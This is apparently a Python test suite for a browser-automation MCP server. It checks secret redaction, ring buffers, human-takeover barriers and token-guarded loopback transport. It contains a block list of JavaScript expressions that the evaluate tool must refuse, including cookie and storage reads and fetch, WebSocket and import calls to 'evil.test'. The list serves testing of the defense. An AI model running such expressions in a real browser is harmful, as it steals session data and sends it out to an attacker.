"""Tests for browser-host advanced MCP debug tools, redaction, takeover barriers, and Windows loopback fallback."""

from __future__ import annotations

import json
import os
from pathlib import Path
import socket
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

PLUGIN_ROOT = Path(__file__).resolve().parent.parent
if str(PLUGIN_ROOT) not in sys.path:
    sys.path.insert(0, str(PLUGIN_ROOT))

from backend.browser_engine import (
    BrowserEngine,
    MAX_CONSOLE_BUFFER,
    MAX_NETWORK_BUFFER,
    _SessionState,
    _TabState,
)
from backend.engine_adapters import EngineBrowserPageAdapter
from backend.errors import BrowserEngineError
from backend.main import _resolve_mcp_socket_target
from backend.mcp_errors import BrowserToolError
from backend.mcp_token_uds import (
    BrowserHostUdsServer,
    InMemoryTokenStore,
    _uds_roundtrip,
    is_tcp_endpoint,
    parse_tcp_loopback_endpoint,
    validate_tcp_loopback_bind_host,
)
from backend.mcp_tools import InMemoryStubPageEngine, MAX_EVAL_RESULT_BYTES, McpToolDispatcher
from backend.mcp_takeover_service import P13BrowserService
from backend.takeover_notifications import InMemoryNotificationSink


def _rpc_roundtrip(proc: subprocess.Popen[str], msg: dict[str, object]) -> dict[str, object]:
    assert proc.stdin is not None and proc.stdout is not None
    proc.stdin.write(json.dumps(msg, ensure_ascii=False) + "\n")
    proc.stdin.flush()
    line = proc.stdout.readline()
    assert line, "stdio bridge terminated unexpectedly"
    return json.loads(line)


class _FakePipeClient:
    def __init__(self, handler=None) -> None:
        self.calls: list[tuple[str, dict[str, object] | None, str | None, float]] = []
        self._handler = handler

    @property
    def pid(self) -> int | None:
        return None

    @property
    def returncode(self) -> int | None:
        return None

    def close(self) -> None:
        return None

    def call(self, method: str, params=None, *, session_id=None, timeout=10.0):
        self.calls.append((method, params, session_id, timeout))
        if self._handler is not None:
            return self._handler(method, params, session_id, timeout)
        if method == "Page.getNavigationHistory":
            return {"currentIndex": 0, "entries": [{"id": 1, "url": "https://app.example.test/page", "title": "App Page"}]}
        return {}


class McpV2ToolsTests(unittest.TestCase):
    """Verify the 5 advanced MCP tools, ring buffers, redaction, validation, and takeover barriers."""

    def test_tool_list_contains_all_sixteen_tools(self) -> None:
        service = P13BrowserService(engine=InMemoryStubPageEngine())
        names = {tool["name"] for tool in service.dispatcher.list_tools()}
        self.assertEqual(len(names), 16)
        self.assertTrue(
            {
                "browser_console_messages",
                "browser_network_requests",
                "browser_select_page",
                "browser_press_key",
                "browser_evaluate",
            }.issubset(names)
        )

    def test_console_messages_filter_limit_ring_buffer_and_redaction(self) -> None:
        engine = InMemoryStubPageEngine()
        service = P13BrowserService(engine=engine)
        sid = "sess-console"
        page_id = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://example.test"})["structuredContent"]["page_id"]

        for i in range(250):
            engine.record_console_message(sid, page_id, level="log", text=f"msg-{i}")
        engine.record_console_message(
            sid,
            page_id,
            level="error",
            text="Auth failed Authorization: Bearer super-secret-jwt token=abc123 cookie=sid=xyz",
        )
        engine.record_console_message(sid, page_id, level="warn", text="Deprecated API password=my-pass")

        all_res = service.dispatcher.call_tool(sid, "browser_console_messages", {"page_id": page_id, "limit": 200})
        self.assertFalse(all_res["isError"])
        msgs = all_res["structuredContent"]["messages"]
        self.assertEqual(len(msgs), 200)
        self.assertNotIn("msg-0", json.dumps(msgs))

        err_res = service.dispatcher.call_tool(sid, "browser_console_messages", {"page_id": page_id, "level": "error"})
        self.assertFalse(err_res["isError"])
        err_msgs = err_res["structuredContent"]["messages"]
        self.assertEqual(len(err_msgs), 1)
        serialized = json.dumps(err_msgs)
        self.assertNotIn("super-secret-jwt", serialized)
        self.assertNotIn("abc123", serialized)
        self.assertNotIn("sid=xyz", serialized)
        self.assertIn("[REDACTED]", serialized)

        warn_res = service.dispatcher.call_tool(sid, "browser_console_messages", {"page_id": page_id, "level": "warning"})
        self.assertFalse(warn_res["isError"])
        warn_serialized = json.dumps(warn_res["structuredContent"]["messages"])
        self.assertNotIn("my-pass", warn_serialized)
        self.assertIn("[REDACTED]", warn_serialized)

        bad_level = service.dispatcher.call_tool(sid, "browser_console_messages", {"page_id": page_id, "level": "fatal"})
        self.assertTrue(bad_level["isError"])
        self.assertEqual(bad_level["structuredContent"]["error"]["code"], "invalid_argument")

        bad_limit = service.dispatcher.call_tool(sid, "browser_console_messages", {"page_id": page_id, "limit": True})
        self.assertTrue(bad_limit["isError"])
        self.assertEqual(bad_limit["structuredContent"]["error"]["code"], "invalid_argument")

        # Cross-session page access is rejected.
        cross = service.dispatcher.call_tool("other-session", "browser_console_messages", {"page_id": page_id})
        self.assertTrue(cross["isError"])
        self.assertEqual(cross["structuredContent"]["error"]["code"], "page_not_found")

    def test_network_requests_whitelist_redaction_filter_and_ring_buffer(self) -> None:
        engine = InMemoryStubPageEngine()
        service = P13BrowserService(engine=engine)
        sid = "sess-net"
        page_id = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://example.test"})["structuredContent"]["page_id"]

        for i in range(230):
            engine.record_network_request(
                sid,
                page_id,
                {
                    "request_id": f"r-{i}",
                    "url": f"https://api.example.test/items/{i}",
                    "method": "get",
                    "status": 200,
                    "resource_type": "Fetch",
                    "duration_ms": 12.345,
                },
            )
        engine.record_network_request(
            sid,
            page_id,
            {
                "request_id": "r-secret",
                "url": "https://api.example.test/login?access_token=secret-url-tok&ok=1",
                "method": "post",
                "status": 401,
                "resource_type": "XHR",
                "duration_ms": 45.67,
                "failed": True,
                "error_text": "Unauthorized Bearer raw-err-tok",
                "headers": {"Authorization": "Bearer secret-hdr-tok", "Cookie": "session=secret-cookie"},
                "request_headers": {"Cookie": "a=secret-cookie-2"},
                "response_headers": {"Set-Cookie": "sid=secret-set-cookie"},
                "post_data": '{"password":"secret-body-password"}',
                "body": "secret-body",
            },
        )

        res = service.dispatcher.call_tool(sid, "browser_network_requests", {"page_id": page_id, "limit": 200})
        self.assertFalse(res["isError"])
        reqs = res["structuredContent"]["requests"]
        self.assertEqual(len(reqs), 200)
        raw_json = json.dumps(reqs)
        for secret in (
            "secret-url-tok",
            "raw-err-tok",
            "secret-hdr-tok",
            "secret-cookie",
            "secret-cookie-2",
            "secret-set-cookie",
            "secret-body-password",
            "secret-body",
        ):
            self.assertNotIn(secret, raw_json)

        xhr_res = service.dispatcher.call_tool(
            sid,
            "browser_network_requests",
            {"page_id": page_id, "resource_type": "XHR"},
        )
        self.assertFalse(xhr_res["isError"])
        xhr_items = xhr_res["structuredContent"]["requests"]
        self.assertEqual(len(xhr_items), 1)
        entry = xhr_items[0]
        self.assertEqual(entry["method"], "POST")
        self.assertEqual(entry["status"], 401)
        self.assertEqual(entry["duration_ms"], 45.7)
        self.assertIn("access_token=REDACTED", entry["url"])
        self.assertEqual(
            set(entry.keys()),
            {"request_id", "url", "method", "status", "resource_type", "duration_ms", "failed", "error_text"},
        )

        # Cross-session access fails closed.
        cross = service.dispatcher.call_tool("other-session", "browser_network_requests", {"page_id": page_id})
        self.assertTrue(cross["isError"])
        self.assertEqual(cross["structuredContent"]["error"]["code"], "page_not_found")

    def test_select_page_switches_active_tab_and_enforces_ownership(self) -> None:
        engine = InMemoryStubPageEngine()
        state_events: list[tuple[str, dict[str, object]]] = []
        service = P13BrowserService(
            engine=engine,
            on_session_state_change=lambda s, snap: state_events.append((s, snap)),
        )
        sid = "sess-tabs"
        p1 = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://one.example.test"})["structuredContent"]["page_id"]
        p2 = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://two.example.test"})["structuredContent"]["page_id"]
        other_p = service.dispatcher.call_tool("other", "browser_open", {"url": "https://other.example.test"})["structuredContent"]["page_id"]

        sel_res = service.dispatcher.call_tool(sid, "browser_select_page", {"page_id": p1})
        self.assertFalse(sel_res["isError"])
        self.assertEqual(sel_res["structuredContent"]["page_id"], p1)
        self.assertTrue(sel_res["structuredContent"]["active"])

        pages = service.dispatcher.call_tool(sid, "browser_pages", {})["structuredContent"]["pages"]
        active_map = {item["page_id"]: item["active"] for item in pages}
        self.assertEqual(active_map, {p1: True, p2: False})
        self.assertTrue(any(ev[1].get("page_id") == p1 for ev in state_events))

        cross = service.dispatcher.call_tool(sid, "browser_select_page", {"page_id": other_p})
        self.assertTrue(cross["isError"])
        self.assertEqual(cross["structuredContent"]["error"]["code"], "page_not_found")

    def test_press_key_validation_and_cdp_dispatch(self) -> None:
        engine = InMemoryStubPageEngine()
        service = P13BrowserService(engine=engine)
        sid = "sess-keys"
        page_id = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://example.test"})["structuredContent"]["page_id"]

        ok_enter = service.dispatcher.call_tool(sid, "browser_press_key", {"page_id": page_id, "key": "Enter"})
        self.assertFalse(ok_enter["isError"])
        ok_combo = service.dispatcher.call_tool(
            sid,
            "browser_press_key",
            {"page_id": page_id, "key": "a", "modifiers": ["Ctrl", "ctrl"]},
        )
        self.assertFalse(ok_combo["isError"])
        self.assertEqual(ok_combo["structuredContent"]["modifiers"], ["ctrl"])

        for bad_args in (
            {"page_id": page_id, "key": "DropAllKeys"},
            {"page_id": page_id, "key": "a\n"},
            {"page_id": page_id, "key": "a", "modifiers": ["super"]},
            {"page_id": page_id, "key": "a", "modifiers": "ctrl"},
        ):
            res = service.dispatcher.call_tool(sid, "browser_press_key", bad_args)
            self.assertTrue(res["isError"], f"expected invalid_argument for {bad_args}")
            self.assertEqual(res["structuredContent"]["error"]["code"], "invalid_argument")

    def test_evaluate_security_blocks_redaction_truncation_and_timeout(self) -> None:
        seen_timeouts: list[float] = []

        def _fake_eval(_sid: str, _pid: str, expr: str, timeout_s: float):
            seen_timeouts.append(timeout_s)
            if expr == "secret_obj":
                return {
                    "ok": True,
                    "cookie": "raw-cookie-val",
                    "authorization": "Bearer raw-auth-val",
                    "note": "user token=raw-inline-tok",
                    "nested": {"password": "raw-password"},
                }
            if expr == "huge_str":
                return "x" * (MAX_EVAL_RESULT_BYTES + 2048)
            if expr == "timeout_expr":
                raise BrowserToolError("timeout", "Evaluation timed out.", retryable=True)
            return {"title": "OK", "count": 3}

        engine = InMemoryStubPageEngine(eval_handler=_fake_eval)
        service = P13BrowserService(engine=engine)
        sid = "sess-eval"
        page_id = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://example.test"})["structuredContent"]["page_id"]

        for blocked_expr in (
            "document.cookie",
            "localStorage.getItem('x')",
            "sessionStorage.clear()",
            "window['cookie']",
            "fetch('https://evil.test')",
            "new XMLHttpRequest()",
            "new WebSocket('wss://evil.test')",
            "navigator.clipboard.readText()",
            "eval('1+1')",
            "new Function('return 1')",
            "import('https://evil.test/x.js')",
        ):
            res = service.dispatcher.call_tool(sid, "browser_evaluate", {"page_id": page_id, "expression": blocked_expr})
            self.assertTrue(res["isError"], f"expected evaluate_blocked for {blocked_expr}")
            self.assertEqual(res["structuredContent"]["error"]["code"], "evaluate_blocked")

        # Sensitive object keys and inline tokens are redacted.
        secret_res = service.dispatcher.call_tool(sid, "browser_evaluate", {"page_id": page_id, "expression": "secret_obj"})
        self.assertFalse(secret_res["isError"])
        serialized = json.dumps(secret_res["structuredContent"])
        for secret in ("raw-cookie-val", "raw-auth-val", "raw-inline-tok", "raw-password"):
            self.assertNotIn(secret, serialized)
        self.assertIn("[REDACTED]", serialized)

        # Oversized output is truncated and flagged.
        huge_res = service.dispatcher.call_tool(sid, "browser_evaluate", {"page_id": page_id, "expression": "huge_str"})
        self.assertFalse(huge_res["isError"])
        self.assertTrue(huge_res["structuredContent"]["truncated"])
        self.assertLessEqual(len(json.dumps(huge_res["structuredContent"]["result"]).encode("utf-8")), MAX_EVAL_RESULT_BYTES)

        # Timeout clamps cleanly and propagates structured timeout error.
        to_res = service.dispatcher.call_tool(
            sid,
            "browser_evaluate",
            {"page_id": page_id, "expression": "timeout_expr", "timeout_seconds": 999},
        )
        self.assertTrue(to_res["isError"])
        self.assertEqual(to_res["structuredContent"]["error"]["code"], "timeout")
        self.assertEqual(seen_timeouts[-1], 10.0)

        # Logs never leak raw expressions or evaluated secrets.
        joined_logs = "\n".join(service.collected_logs())
        self.assertNotIn("secret_obj", joined_logs)
        self.assertNotIn("raw-cookie-val", joined_logs)

    def test_all_five_new_tools_blocked_during_takeover_and_awaiting_human(self) -> None:
        engine = InMemoryStubPageEngine()
        service = P13BrowserService(engine=engine, notification_sink=InMemoryNotificationSink())
        sid = "sess-v2-barrier"
        page_id = service.dispatcher.call_tool(sid, "browser_open", {"url": "https://example.test"})["structuredContent"]["page_id"]

        new_calls = [
            ("browser_console_messages", {"page_id": page_id}),
            ("browser_network_requests", {"page_id": page_id}),
            ("browser_select_page", {"page_id": page_id}),
            ("browser_press_key", {"page_id": page_id, "key": "Enter"}),
            ("browser_evaluate", {"page_id": page_id, "expression": "document.title"}),
        ]

        service.control(sid, action="takeover", page_id=page_id)
        for name, args in new_calls:
            res = service.dispatcher.call_tool(sid, name, args)
            self.assertTrue(res["isError"], f"{name} must be blocked in human_takeover")
            self.assertEqual(res["structuredContent"]["error"]["code"], "user_takeover")

        service.control(sid, action="handback")
        service.takeover.trigger_awaiting_human(sid, reason="login", page_id=page_id)
        for name, args in new_calls:
            res = service.dispatcher.call_tool(sid, name, args)
            self.assertTrue(res["isError"], f"{name} must be blocked in awaiting_human")
            self.assertEqual(res["structuredContent"]["error"]["code"], "user_takeover")

        service.control(sid, action="handback")
        res_after = service.dispatcher.call_tool(sid, "browser_select_page", {"page_id": page_id})
        self.assertFalse(res_after["isError"])

        eval_after = service.dispatcher.call_tool(sid, "browser_evaluate", {"page_id": page_id, "expression": "document.title"})
        self.assertTrue(eval_after["isError"])
        self.assertEqual(eval_after["structuredContent"]["error"]["code"], "evaluate_blocked")
        self.assertEqual(eval_after["structuredContent"]["error"]["details"]["reason"], "human_takeover_disabled")

    def test_engine_cdp_ring_buffers_select_tab_press_key_and_evaluate(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sd-bh-v2-") as tmp:
            engine = BrowserEngine(data_root=Path(tmp), search_paths=(), env_path="")
            fake_client = _FakePipeClient(
                handler=lambda method, params, _sid, _to: (
                    {"result": {"type": "object", "value": {"token": "cdp-secret", "page": "ok"}}}
                    if method == "Runtime.evaluate" and (params or {}).get("expression") == "getState()"
                    else (
                        {"exceptionDetails": {"text": "Uncaught", "exception": {"description": "Error: Bearer exc-secret"}}}
                        if method == "Runtime.evaluate" and (params or {}).get("expression") == "boom()"
                        else (
                            {"currentIndex": 0, "entries": [{"id": 1, "url": "https://app.example.test/page", "title": "App"}]}
                            if method == "Page.getNavigationHistory"
                            else {}
                        )
                    )
                )
            )
            engine._client = fake_client
            engine._runtime = object()  # type: ignore[assignment]
            sess = _SessionState(chat_session_id="s1", browser_context_id="ctx-1", owner_mode="agent")
            t1 = _TabState(tab_id="tab-1", chat_session_id="s1", target_id="tgt-1", cdp_session_id="cdp-1", browser_context_id="ctx-1", owner_mode="agent")
            t2 = _TabState(tab_id="tab-2", chat_session_id="s1", target_id="tgt-2", cdp_session_id="cdp-2", browser_context_id="ctx-1", owner_mode="agent")
            sess.tab_ids = ["tab-1", "tab-2"]
            sess.active_tab_id = "tab-2"
            engine._sessions["s1"] = sess
            engine._tabs = {"tab-1": t1, "tab-2": t2}
            engine._tabs_by_cdp_sid = {"cdp-1": t1, "cdp-2": t2}

            # Flood console and network buffers beyond capacity.
            for i in range(MAX_CONSOLE_BUFFER + 25):
                engine._handle_cdp_event(
                    "Runtime.consoleAPICalled",
                    {"type": "log", "args": [{"value": f"c-{i}"}], "timestamp": i},
                    "cdp-1",
                )
            engine._handle_cdp_event(
                "Runtime.exceptionThrown",
                {"exceptionDetails": {"text": "Uncaught", "exception": {"description": "token=exc-tok"}}, "timestamp": 999},
                "cdp-1",
            )
            for i in range(MAX_NETWORK_BUFFER + 15):
                engine._handle_cdp_event(
                    "Network.requestWillBeSent",
                    {
                        "requestId": f"req-{i}",
                        "type": "Fetch",
                        "request": {
                            "url": f"https://api.example.test/v1/{i}?token=url-secret",
                            "method": "GET",
                            "headers": {"Authorization": "Bearer hdr-secret", "Cookie": "sid=cookie-secret"},
                            "postData": "body-secret",
                        },
                    },
                    "cdp-1",
                )
                engine._handle_cdp_event(
                    "Network.responseReceived",
                    {
                        "requestId": f"req-{i}",
                        "type": "Fetch",
                        "response": {
                            "url": f"https://api.example.test/v1/{i}?token=url-secret",
                            "status": 200,
                            "remoteIPAddress": "93.184.216.34",
                            "remotePort": 443,
                        },
                    },
                    "cdp-1",
                )

            adapter = EngineBrowserPageAdapter(engine)
            c_rows = adapter.console_messages("s1", "tab-1", limit=200)
            self.assertEqual(len(c_rows), MAX_CONSOLE_BUFFER)
            self.assertNotIn("exc-tok", json.dumps(c_rows))

            n_rows = adapter.network_requests("s1", "tab-1", limit=200)
            self.assertEqual(len(n_rows), MAX_NETWORK_BUFFER)
            n_json = json.dumps(n_rows)
            for secret in ("url-secret", "hdr-secret", "cookie-secret", "body-secret"):
                self.assertNotIn(secret, n_json)

            # Active tab switch via adapter
            adapter.select_page("s1", "tab-1")
            self.assertEqual(engine.active_tab_for_session("s1").tab_id, "tab-1")

            # Key dispatch via CDP includes modifiers bitmask and omits text when ctrl held.
            adapter.press_key("s1", "tab-1", key="a", modifiers=("ctrl",))
            key_calls = [c for c in fake_client.calls if c[0] == "Input.dispatchKeyEvent"]
            self.assertEqual(len(key_calls), 2)
            self.assertEqual(key_calls[0][1]["modifiers"], 2)
            self.assertNotIn("text", key_calls[0][1])

            # Evaluate redacts return value and exception text.
            eval_ok = adapter.evaluate_js("s1", "tab-1", expression="getState()")
            self.assertNotIn("cdp-secret", json.dumps(eval_ok))
            self.assertEqual(eval_ok["result"]["token"], "[REDACTED]")

            with self.assertRaises(BrowserToolError) as exc_ctx:
                adapter.evaluate_js("s1", "tab-1", expression="boom()")
            self.assertEqual(exc_ctx.exception.code, "evaluate_failed")
            self.assertNotIn("exc-secret", exc_ctx.exception.message)

            # Closing tab clears ring buffers and updates active tab.
            engine.close_tab("tab-1")
            self.assertEqual(len(t1.console_messages), 0)
            self.assertEqual(len(t1.network_requests), 0)
            self.assertEqual(engine.active_tab_for_session("s1").tab_id, "tab-2")


class CrossPlatformTransportTests(unittest.TestCase):
    """Verify POSIX unchanged, Windows AF_UNIX skips chmod, and loopback TCP fallback enforces token."""

    def test_rejects_non_loopback_bind_and_endpoints(self) -> None:
        for bad_host in ("0.0.0.0", "::", "192.168.1.10", "example.com", ""):
            with self.assertRaises(ValueError):
                validate_tcp_loopback_bind_host(bad_host)

        for bad_ep in (
            "tcp://0.0.0.0:12345",
            "tcp://192.168.0.5:12345",
            "tcp://localhost:12345",
            "tcp://user:pw@127.0.0.1:12345",
            "tcp://127.0.0.1:12345/path",
        ):
            with self.assertRaises(ValueError):
                parse_tcp_loopback_endpoint(bad_ep)

        self.assertEqual(parse_tcp_loopback_endpoint("tcp://127.0.0.1:43210"), ("127.0.0.1", 43210))
        self.assertTrue(is_tcp_endpoint("tcp://127.0.0.1:43210"))

    def test_windows_af_unix_skips_posix_chmod_and_main_resolver(self) -> None:
        engine = InMemoryStubPageEngine()
        dispatcher = McpToolDispatcher(engine=engine, takeover=P13BrowserService().takeover)
        store = InMemoryTokenStore()
        srv = BrowserHostUdsServer(dispatcher=dispatcher, token_store=store)
        with (
            mock.patch("backend.mcp_token_uds._is_posix", return_value=False),
            mock.patch("backend.mcp_token_uds._supports_af_unix", return_value=True),
            mock.patch("backend.mcp_token_uds.os.chmod") as chmod_mock,
        ):
            endpoint = srv.start()
            try:
                self.assertEqual(srv.transport_mode, "af_unix")
                self.assertFalse(is_tcp_endpoint(endpoint))
                chmod_mock.assert_not_called()
            finally:
                srv.stop()

        with tempfile.TemporaryDirectory(prefix="sd-bh-win-") as tmp:
            rt_dir = Path(tmp) / "rt"
            with (
                mock.patch("backend.main._is_posix", return_value=False),
                mock.patch("backend.main.os.chmod") as main_chmod,
            ):
                target, _fallback = _resolve_mcp_socket_target(rt_dir)
                self.assertTrue(str(target).endswith("mcp.sock"))
                main_chmod.assert_not_called()

    def test_windows_tcp_loopback_fallback_requires_token_and_works_with_stdio_bridge(self) -> None:
        engine = InMemoryStubPageEngine()
        service = P13BrowserService(engine=engine, bridge_token="one-time-bridge-secret")
        with mock.patch("backend.mcp_token_uds._supports_af_unix", return_value=False):
            endpoint = service.start_uds()
            try:
                self.assertTrue(is_tcp_endpoint(endpoint))
                self.assertEqual(service.uds_server.transport_mode, "tcp_loopback")
                host, port = parse_tcp_loopback_endpoint(endpoint)
                self.assertEqual(host, "127.0.0.1")
                self.assertGreater(port, 1024)

                # Empty or wrong token is rejected.
                missing = _uds_roundtrip(endpoint, session_id="s1", agent_id="a1", profile_id="p1", token="", method="ping")
                self.assertEqual(missing["error"], "unauthorized")
                wrong = _uds_roundtrip(endpoint, session_id="s1", agent_id="a1", profile_id="p1", token="wrong", method="ping")
                self.assertEqual(wrong["error"], "unauthorized")

                # Valid bridge token succeeds.
                ok = _uds_roundtrip(
                    endpoint,
                    session_id="s1",
                    agent_id="a1",
                    profile_id="p1",
                    token="one-time-bridge-secret",
                    method="tools/list",
                )
                self.assertTrue(ok["ok"])
                self.assertEqual(len(ok["result"]["tools"]), 16)

                # stdio bridge works end-to-end against tcp://127.0.0.1:<port>
                env = os.environ.copy()
                env["PYTHONPATH"] = str(PLUGIN_ROOT)
                env["SOIADECK_BROWSER_MCP_TOKEN"] = "one-time-bridge-secret"
                proc = subprocess.Popen(
                    [
                        sys.executable,
                        "-P",
                        "-m",
                        "backend.mcp_token_uds",
                        "--socket",
                        endpoint,
                        "--session-id",
                        "s1",
                        "--agent-id",
                        "a1",
                        "--profile-id",
                        "p1",
                    ],
                    stdin=subprocess.PIPE,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    env=env,
                )
                try:
                    init = _rpc_roundtrip(proc, {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
                    self.assertEqual(init["result"]["serverInfo"]["name"], "soiadeck-browser-host")
                    self.assertEqual(init["result"]["serverInfo"]["version"], "0.1.7")
                finally:
                    for pipe in (proc.stdin, proc.stdout, proc.stderr):
                        if pipe is not None and not pipe.closed:
                            pipe.close()
                    proc.wait(timeout=5)
            finally:
                service.stop()

    def test_windows_af_unix_bind_oserror_falls_back_to_loopback(self) -> None:
        engine = InMemoryStubPageEngine()
        service = P13BrowserService(engine=engine, bridge_token="win-bind-fallback-tok")
        real_socket = socket.socket

        def _fake_socket(family=-1, type=-1, proto=-1, fileno=None):
            if hasattr(socket, "AF_UNIX") and family == socket.AF_UNIX:
                raise OSError("AF_UNIX bind unavailable")
            return real_socket(family, type, proto, fileno)

        with (
            mock.patch("backend.mcp_token_uds._is_posix", return_value=False),
            mock.patch("backend.mcp_token_uds._supports_af_unix", return_value=True),
            mock.patch("backend.mcp_token_uds.socket.socket", side_effect=_fake_socket),
        ):
            endpoint = service.start_uds()
            try:
                self.assertEqual(service.uds_server.transport_mode, "tcp_loopback")
                self.assertTrue(endpoint.startswith("tcp://127.0.0.1:"))
                ok = _uds_roundtrip(
                    endpoint,
                    session_id="s1",
                    agent_id="a1",
                    profile_id="p1",
                    token="win-bind-fallback-tok",
                    method="ping",
                )
                self.assertTrue(ok["ok"])
            finally:
                service.stop()


if __name__ == "__main__":
    unittest.main()
